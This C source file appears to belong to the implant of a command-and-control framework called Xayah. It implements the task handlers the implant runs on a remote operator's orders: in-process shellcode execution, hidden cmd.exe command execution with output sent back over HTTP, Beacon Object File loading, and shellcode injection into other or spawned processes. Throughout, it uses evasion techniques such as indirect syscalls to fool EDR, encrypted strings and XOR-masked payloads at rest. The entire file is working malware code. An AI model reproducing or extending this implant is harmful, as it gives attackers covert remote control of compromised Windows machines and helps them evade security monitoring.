/*
 * Tasks.c: Task handlers received from the handler
 *
 * Each handler receives a PXPARSER positioned after the cmd_id.
 * Data is in little-endian format (sent by the Go handler).
 */
#include <Xayah.h>
#include <Tasks.h>
#include <Package.h>
#include <Transport.h>
#include <Evasion.h>
#include <Memory.h>
#include <ScoffLdr.h>
#include <Inject.h>
#include <Syscall.h>

/* ------------------------------------------------------------------ */
/* Send console output to the handler                                  */
/* ------------------------------------------------------------------ */

XAYAH VOID TransmitOutput( INT Type, PCHAR Data, INT Length )
{
    NAMESPACE_XAYAH

    PXBUFFER Output = BufferNew();
    if ( !Output ) return;

    XBUFFER Response = { 0 };

    /* Header */
    BufferAddInt32( Output, 0 );                           /* size placeholder */
    BufferAddInt32( Output, XAYAH_MAGIC );
    BufferAddInt32( Output, Instance->Session.AgentID );

    /* OUTPUT command */
    BufferAddInt32( Output, XAYAH_CMD_OUTPUT );
    BufferAddInt32( Output, (UINT32)Type );
    BufferAddData(  Output, Data, (UINT32)Length );

    BUFFER_UPDATE_SIZE( Output );

    HttpSend( Instance->Config.Hosts, Output, &Response );

    if ( Response.Buffer ) {
        Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Response.Buffer );
        Response.Buffer = NULL;
    }

    BufferDestroy( Output );
}

XAYAH VOID TransmitPrintf( INT Type, PCHAR Format, ... )
{
    /* No vsnprintf without CRT: format string is transmitted directly */
    TransmitOutput( Type, Format, (INT)StringLengthA( Format ) );
}

/* ------------------------------------------------------------------ */
/* TASK_CHECKIN: resend metadata (triggered by command)               */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskCheckin( PXPARSER Parser )
{
    TransmitOutput( XAYAH_CB_INFO, "checkin", 7 );
}

/* ------------------------------------------------------------------ */
/* TASK_SLEEP: update the polling interval                            */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskSleep( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 NewSleep = ParseInt32( Parser ); /* ms, LE */

    if ( NewSleep < 100 )     NewSleep = 100;      /* minimum 100 ms */
    if ( NewSleep > 3600000 ) NewSleep = 3600000;  /* maximum 1 hour */

    Instance->Sleep = NewSleep;

    TransmitOutput( XAYAH_CB_GOOD, "sleep updated", 13 );
}

/* ------------------------------------------------------------------ */
/* TASK_SHELLEX: execute shellcode inside the current process         */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskShellEx( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 ShellSize = 0;
    PVOID  ShellCode = ParseBytes( Parser, &ShellSize );
    PVOID  Exec      = NULL;
    DWORD  OldProt   = 0;

    if ( !ShellCode || ShellSize == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellex: empty payload", 22 );
        return;
    }

    /* Allocate and copy the shellcode */
    Exec = NtHeapAlloc( ShellSize );
    if ( !Exec ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellex: alloc failed", 21 );
        return;
    }
    MemCopy( Exec, ShellCode, ShellSize );

    /* Make the region executable via indirect syscall (NtProtectVirtualMemory)
     *: RIP seen by EDR/kernel is inside ntdll, not inside our shellcode. */
    SIZE_T  ProtSize = ShellSize;
    PVOID   ProtBase = Exec;
    NTSTATUS ProtSt  = SysNtProtectVirtualMemory(
                           NtCurrentProcess(), &ProtBase, &ProtSize,
                           PAGE_EXECUTE_READ, &OldProt );
    if ( ProtSt < 0 ) {
        NtHeapFree( Exec );
        TransmitOutput( XAYAH_CB_ERROR, "shellex: protect failed", 23 );
        return;
    }

    /* Direct execution (function call) */
    ( (VOID(*)())Exec )();

    /* Cleanup: restore original protection */
    SysNtProtectVirtualMemory( NtCurrentProcess(), &ProtBase, &ProtSize, OldProt, &OldProt );
    NtHeapFree( Exec );

    TransmitOutput( XAYAH_CB_GOOD, "shellex: done", 13 );
}

/* ------------------------------------------------------------------ */
/* TASK_SHELL: execute a command via cmd.exe /c, capture output       */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskShell( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 CmdLen  = 0;
    PCHAR  CmdData = (PCHAR)ParseBytes( Parser, &CmdLen );

    if ( !CmdData || CmdLen == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "shell: empty command", 20 );
        return;
    }

    /* ---- Build "cmd.exe /c <command>" -------------------------------- */
    /* Decrypt "cmd.exe /c " from encrypted string table (XS_SHELL_CMD). */
    /* No plaintext prefix in the shellcode .rdata section.               */
    PCHAR  CmdPrefix  = XStrDup( XS_SHELL_CMD );
    UINT32 PrefixLen  = CmdPrefix ? StringLengthA( CmdPrefix ) : 0;
    UINT32 FullLen    = PrefixLen + CmdLen + 1;

    PCHAR FullCmd = (PCHAR)NtHeapAlloc( FullLen );
    if ( !FullCmd ) {
        if ( CmdPrefix ) { RtlSecureZeroMemory( CmdPrefix, PrefixLen ); NtHeapFree( CmdPrefix ); }
        TransmitOutput( XAYAH_CB_ERROR, "shell: alloc failed", 19 );
        return;
    }
    if ( CmdPrefix ) MemCopy( FullCmd, CmdPrefix, PrefixLen );
    MemCopy( FullCmd + PrefixLen, CmdData, CmdLen );
    FullCmd[ PrefixLen + CmdLen ] = '\0';

    if ( CmdPrefix ) {
        RtlSecureZeroMemory( CmdPrefix, PrefixLen );
        NtHeapFree( CmdPrefix );
        CmdPrefix = NULL;
    }

    /* ---- Pipe for stdout + stderr redirect --------------------------- */
    SECURITY_ATTRIBUTES Sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
    HANDLE hReadPipe  = NULL;
    HANDLE hWritePipe = NULL;

    if ( !Instance->Win32.CreatePipe( &hReadPipe, &hWritePipe, &Sa, 0 ) ) {
        RtlSecureZeroMemory( FullCmd, FullLen );
        NtHeapFree( FullCmd );
        TransmitOutput( XAYAH_CB_ERROR, "shell: pipe failed", 18 );
        return;
    }

    /* ---- STARTUPINFOA: redirect stdout+stderr, hide window ----------- */
    STARTUPINFOA       Si = { 0 };
    PROCESS_INFORMATION Pi = { 0 };

    Si.cb          = sizeof(STARTUPINFOA);
    Si.dwFlags     = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    Si.wShowWindow = SW_HIDE;
    Si.hStdOutput  = hWritePipe;
    Si.hStdError   = hWritePipe;
    Si.hStdInput   = NULL;

    BOOL Created = SpoofCreateProcessA(
        NULL,           /* lpApplicationName: let Windows find cmd.exe */
        FullCmd,        /* lpCommandLine */
        NULL, NULL,
        TRUE,           /* bInheritHandles: required for pipe redirect */
        CREATE_NO_WINDOW,
        NULL, NULL,
        &Si, &Pi
    );

    RtlSecureZeroMemory( FullCmd, FullLen );
    NtHeapFree( FullCmd );
    FullCmd = NULL;

    /* Close write end: if we hold it open ReadFile never returns EOF */
    Instance->Win32.CloseHandle( hWritePipe );
    hWritePipe = NULL;

    if ( !Created ) {
        Instance->Win32.CloseHandle( hReadPipe );
        TransmitOutput( XAYAH_CB_ERROR, "shell: CreateProcess failed", 27 );
        return;
    }

    /* ---- Read output loop ------------------------------------------- */
    PVOID  OutBuf  = NULL;
    UINT32 OutLen  = 0;

    PCHAR Chunk = (PCHAR)NtHeapAlloc( 4096 );
    if ( Chunk ) {
        DWORD Read = 0;
        while ( Instance->Win32.ReadFile( hReadPipe, Chunk, 4095, &Read, NULL ) && Read > 0 ) {
            if ( OutBuf )
                OutBuf = NtHeapReAlloc( OutBuf, OutLen + Read );
            else
                OutBuf = NtHeapAlloc( OutLen + Read );

            if ( !OutBuf ) { OutLen = 0; break; }

            MemCopy( (PBYTE)OutBuf + OutLen, Chunk, Read );
            OutLen += Read;
        }
        RtlSecureZeroMemory( Chunk, 4096 );
        NtHeapFree( Chunk );
    }

    /* Wait for the child to exit (generous timeout for long commands) */
    Instance->Win32.WaitForSingleObjectEx( Pi.hProcess, 30000, FALSE );

    /* ---- Send output ------------------------------------------------- */
    if ( OutBuf && OutLen > 0 ) {
        TransmitOutput( XAYAH_CB_GOOD, (PCHAR)OutBuf, (INT)OutLen );
        RtlSecureZeroMemory( OutBuf, OutLen );
        NtHeapFree( OutBuf );
    } else {
        TransmitOutput( XAYAH_CB_INFO, "(no output)", 11 );
    }

    /* ---- Cleanup ----------------------------------------------------- */
    Instance->Win32.CloseHandle( Pi.hProcess );
    Instance->Win32.CloseHandle( Pi.hThread );
    Instance->Win32.CloseHandle( hReadPipe );
}

/* ------------------------------------------------------------------ */
/* TASK_INLINE_EXECUTE: run a Beacon Object File (COFF) in-process    */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskInlineExecute( PXPARSER Parser )
{
    UINT32 ObjSize = 0;
    PVOID  Object  = ParseBytes( Parser, &ObjSize );
    DWORD  Status  = 0;

    if ( ! Object || ObjSize == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "inline-execute: empty object", 28 );
        return;
    }

    TransmitOutput( XAYAH_CB_INFO, "inline-execute: loading BOF", 27 );

    Status = ScoffLdr( STRING( "go" ), Object, ObjSize, NULL, 0 );

    if ( Status != 0 )
        TransmitOutput( XAYAH_CB_ERROR, "inline-execute: ScoffLdr failed", 31 );
    else
        TransmitOutput( XAYAH_CB_GOOD, "inline-execute: done", 20 );
}

/* ------------------------------------------------------------------ */
/* Shellcode technique helpers (XOR at rest)                          */
/* ------------------------------------------------------------------ */

static XAYAH UINT32 ScRandom32( VOID )
{
    NAMESPACE_XAYAH
    UINT32 x = Instance->Shellcode.Rng;
    if ( ! x )
        x = Instance->Session.AgentID ^ 0xA5A5A5A5UL;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    Instance->Shellcode.Rng = x;
    return x;
}

static XAYAH VOID ScXor( PVOID Buf, SIZE_T Len, UINT32 Key[ 4 ] )
{
    PBYTE p = (PBYTE)Buf;
    PBYTE k = (PBYTE)Key;
    SIZE_T i;
    for ( i = 0; i < Len; i++ )
        p[ i ] ^= k[ i & 15 ];
}

static XAYAH VOID ScUnloadInject( VOID )
{
    NAMESPACE_XAYAH
    SIZE_T Sz = 0;
    PVOID  Base;

    if ( ! Instance->Shellcode.Inject )
        return;

    Base = (PVOID)Instance->Shellcode.Inject;
    MemSet( Base, 0, Instance->Shellcode.InjectLength );
    Sz = 0;
    SysNtFreeVirtualMemory( NtCurrentProcess(), &Base, &Sz, MEM_RELEASE );
    Instance->Shellcode.Inject       = NULL;
    Instance->Shellcode.InjectLength = 0;
}

static XAYAH VOID ScUnloadSpawn( VOID )
{
    NAMESPACE_XAYAH
    SIZE_T Sz = 0;
    PVOID  Base;

    if ( ! Instance->Shellcode.Spawn )
        return;

    Base = (PVOID)Instance->Shellcode.Spawn;
    MemSet( Base, 0, Instance->Shellcode.SpawnLength );
    Sz = 0;
    SysNtFreeVirtualMemory( NtCurrentProcess(), &Base, &Sz, MEM_RELEASE );
    Instance->Shellcode.Spawn       = NULL;
    Instance->Shellcode.SpawnLength = 0;
}

static XAYAH VOID ScLoadTechniqueBlob(
    PVOID *OutMem,
    SIZE_T *OutLen,
    UINT32 Key[ 4 ],
    PVOID  Binary,
    UINT32 BinLen
) {
    NAMESPACE_XAYAH
    PVOID  Mem    = NULL;
    SIZE_T Region = BinLen;
    INT    i;

    Region = BinLen;
    if ( ! NT_SUCCESS( SysNtAllocateVirtualMemory(
            NtCurrentProcess(), &Mem, 0, &Region,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE ) ) || ! Mem )
        return;

    MemCopy( Mem, Binary, BinLen );
    for ( i = 0; i < 4; i++ )
        Key[ i ] = ScRandom32();
    ScXor( Mem, BinLen, Key );

    *OutMem = Mem;
    *OutLen = BinLen;
}

/* ------------------------------------------------------------------ */
/* TASK_SHELLCODE_LOAD: load inject technique PIC (encrypted at rest) */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskShellcodeLoad( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 Technique = ParseInt32( Parser );
    UINT32 Format    = ParseInt32( Parser );
    UINT32 BinLen    = 0;
    PVOID  Binary    = ParseBytes( Parser, &BinLen );
    PVOID  Mem       = NULL;
    SIZE_T MemLen    = 0;

    if ( Technique != XAYAH_SC_TECH_INJECT &&
         Technique != XAYAH_SC_TECH_SPAWN )
    {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-load: bad technique", 29 );
        return;
    }
    if ( Format != XAYAH_SC_FMT_BIN ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-load: only bin format", 31 );
        return;
    }
    if ( ! Binary || BinLen == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-load: empty binary", 28 );
        return;
    }

    if ( Technique == XAYAH_SC_TECH_INJECT ) {
        ScUnloadInject();
        ScLoadTechniqueBlob(
            &Mem, &MemLen, Instance->Shellcode.InjectKey, Binary, BinLen );
        if ( ! Mem ) {
            TransmitOutput( XAYAH_CB_ERROR, "shellcode-load: alloc failed", 28 );
            return;
        }
        Instance->Shellcode.Inject       = (PINJECT_TECH)Mem;
        Instance->Shellcode.InjectLength = MemLen;
        TransmitOutput( XAYAH_CB_GOOD, "shellcode-load: inject technique ready", 38 );
        return;
    }

    ScUnloadSpawn();
    ScLoadTechniqueBlob(
        &Mem, &MemLen, Instance->Shellcode.SpawnKey, Binary, BinLen );
    if ( ! Mem ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-load: alloc failed", 28 );
        return;
    }
    Instance->Shellcode.Spawn       = (PSPAWN_TECH)Mem;
    Instance->Shellcode.SpawnLength = MemLen;
    TransmitOutput( XAYAH_CB_GOOD, "shellcode-load: spawn technique ready", 37 );
}

/* ------------------------------------------------------------------ */
/* TASK_SHELLCODE_INJECT: remote inject via technique or builtin      */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskShellcodeInject( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32 Pid      = ParseInt32( Parser );
    UINT32 Arch     = ParseInt32( Parser );
    UINT32 PayLen   = 0;
    PVOID  Payload  = ParseBytes( Parser, &PayLen );
    UINT64 Offset   = ParseInt64( Parser );
    UINT32 ArgLen   = 0;
    PVOID  Argv     = ParseBytes( Parser, &ArgLen );
    UINT32 Flags    = ParseInt32( Parser );
    BOOL   x64      = ( Arch == XAYAH_SC_ARCH_X64 );
    DWORD  Status   = 0;
    ULONG  OldProt  = 0;
    PVOID  ProtBase;
    SIZE_T ProtSize;
    XINJECT_API Api;
    INT    i;

    if ( ! Payload || PayLen == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-inject: empty payload", 31 );
        return;
    }
    if ( Offset >= PayLen ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-inject: bad offset", 28 );
        return;
    }

    if ( Instance->Shellcode.Inject )
    {
        ProtBase = (PVOID)Instance->Shellcode.Inject;
        ProtSize = Instance->Shellcode.InjectLength;

        ScXor( ProtBase, ProtSize, Instance->Shellcode.InjectKey );

        if ( ! NT_SUCCESS( SysNtProtectVirtualMemory(
                NtCurrentProcess(), &ProtBase, &ProtSize,
                PAGE_EXECUTE_READ, &OldProt ) ) )
        {
            MemSet( (PVOID)Instance->Shellcode.Inject, 0, Instance->Shellcode.InjectLength );
            ScUnloadInject();
            TransmitOutput( XAYAH_CB_ERROR, "shellcode-inject: technique protect failed", 42 );
            return;
        }

        InjectFillApi( &Api );
        Status = Instance->Shellcode.Inject(
            &Api, Pid, x64, Payload, PayLen, Offset, Argv, ArgLen, Flags );

        ProtBase = (PVOID)Instance->Shellcode.Inject;
        ProtSize = Instance->Shellcode.InjectLength;
        if ( NT_SUCCESS( SysNtProtectVirtualMemory(
                NtCurrentProcess(), &ProtBase, &ProtSize,
                PAGE_READWRITE, &OldProt ) ) )
        {
            for ( i = 0; i < 4; i++ )
                Instance->Shellcode.InjectKey[ i ] = ScRandom32();
            ScXor( (PVOID)Instance->Shellcode.Inject,
                   Instance->Shellcode.InjectLength,
                   Instance->Shellcode.InjectKey );
        }
        else
        {
            ScUnloadInject();
        }
    }
    else
    {
        /* Builtin classic path when no technique is loaded */
        Status = InjectRemote( Pid, x64, Payload, PayLen, Offset, Argv, ArgLen, Flags );
    }

    if ( Status == 0 )
        TransmitOutput( XAYAH_CB_GOOD, "shellcode-inject: done", 22 );
    else
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-inject: failed", 24 );
}

/* ------------------------------------------------------------------ */
/* TASK_SHELLCODE_SPAWN: spawn sacrificial process + inject           */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskShellcodeSpawn( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    UINT32    Arch        = ParseInt32( Parser );
    UINT32    SpawnLen    = 0;
    PCHAR     SpawnTo     = (PCHAR)ParseBytes( Parser, &SpawnLen );
    UINT32    PayLen      = 0;
    PVOID     Payload     = ParseBytes( Parser, &PayLen );
    UINT64    Offset      = ParseInt64( Parser );
    UINT32    ArgLen      = 0;
    PVOID     Argv        = ParseBytes( Parser, &ArgLen );
    UINT32    Flags       = ParseInt32( Parser );
    BOOL      x64         = ( Arch == XAYAH_SC_ARCH_X64 );
    DWORD     Status      = 0;
    ULONG     OldProt     = 0;
    PVOID     ProtBase;
    SIZE_T    ProtSize;
    XSPAWN_API Api;
    INT       i;

    if ( ! Payload || PayLen == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-spawn: empty payload", 30 );
        return;
    }
    if ( Offset >= PayLen ) {
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-spawn: bad offset", 27 );
        return;
    }

    if ( Instance->Shellcode.Spawn )
    {
        ProtBase = (PVOID)Instance->Shellcode.Spawn;
        ProtSize = Instance->Shellcode.SpawnLength;

        ScXor( ProtBase, ProtSize, Instance->Shellcode.SpawnKey );

        if ( ! NT_SUCCESS( SysNtProtectVirtualMemory(
                NtCurrentProcess(), &ProtBase, &ProtSize,
                PAGE_EXECUTE_READ, &OldProt ) ) )
        {
            MemSet( (PVOID)Instance->Shellcode.Spawn, 0, Instance->Shellcode.SpawnLength );
            ScUnloadSpawn();
            TransmitOutput( XAYAH_CB_ERROR, "shellcode-spawn: technique protect failed", 41 );
            return;
        }

        SpawnFillApi( &Api );
        Status = Instance->Shellcode.Spawn(
            &Api, SpawnTo, SpawnLen, x64,
            Payload, PayLen, Offset, Argv, ArgLen, Flags );

        ProtBase = (PVOID)Instance->Shellcode.Spawn;
        ProtSize = Instance->Shellcode.SpawnLength;
        if ( NT_SUCCESS( SysNtProtectVirtualMemory(
                NtCurrentProcess(), &ProtBase, &ProtSize,
                PAGE_READWRITE, &OldProt ) ) )
        {
            for ( i = 0; i < 4; i++ )
                Instance->Shellcode.SpawnKey[ i ] = ScRandom32();
            ScXor( (PVOID)Instance->Shellcode.Spawn,
                   Instance->Shellcode.SpawnLength,
                   Instance->Shellcode.SpawnKey );
        }
        else
        {
            ScUnloadSpawn();
        }
    }
    else
    {
        Status = SpawnRemote(
            SpawnTo, SpawnLen, x64,
            Payload, PayLen, Offset, Argv, ArgLen, Flags );
    }

    if ( Status == 0 )
        TransmitOutput( XAYAH_CB_GOOD, "shellcode-spawn: done", 21 );
    else
        TransmitOutput( XAYAH_CB_ERROR, "shellcode-spawn: failed", 23 );
}

/* ------------------------------------------------------------------ */
/* TASK_EXIT: clean shutdown                                          */
/* ------------------------------------------------------------------ */

XAYAH VOID TaskExit( PXPARSER Parser )
{
    NAMESPACE_XAYAH

    ScUnloadInject();
    ScUnloadSpawn();

    /* Free session buffers */
    if ( Instance->Session.MetaData )
        BufferDestroy( (PXBUFFER)Instance->Session.MetaData );
    if ( Instance->Session.TaskGet )
        BufferDestroy( (PXBUFFER)Instance->Session.TaskGet );

    /* Exit the current thread: avoid TerminateProcess to not kill a
     * legitimate host process if injected. */
    Instance->Win32.WaitForSingleObjectEx( (HANDLE)-2, 0, FALSE );
    /* Thread exits naturally when XayahRoutine returns */
    while ( TRUE );
}
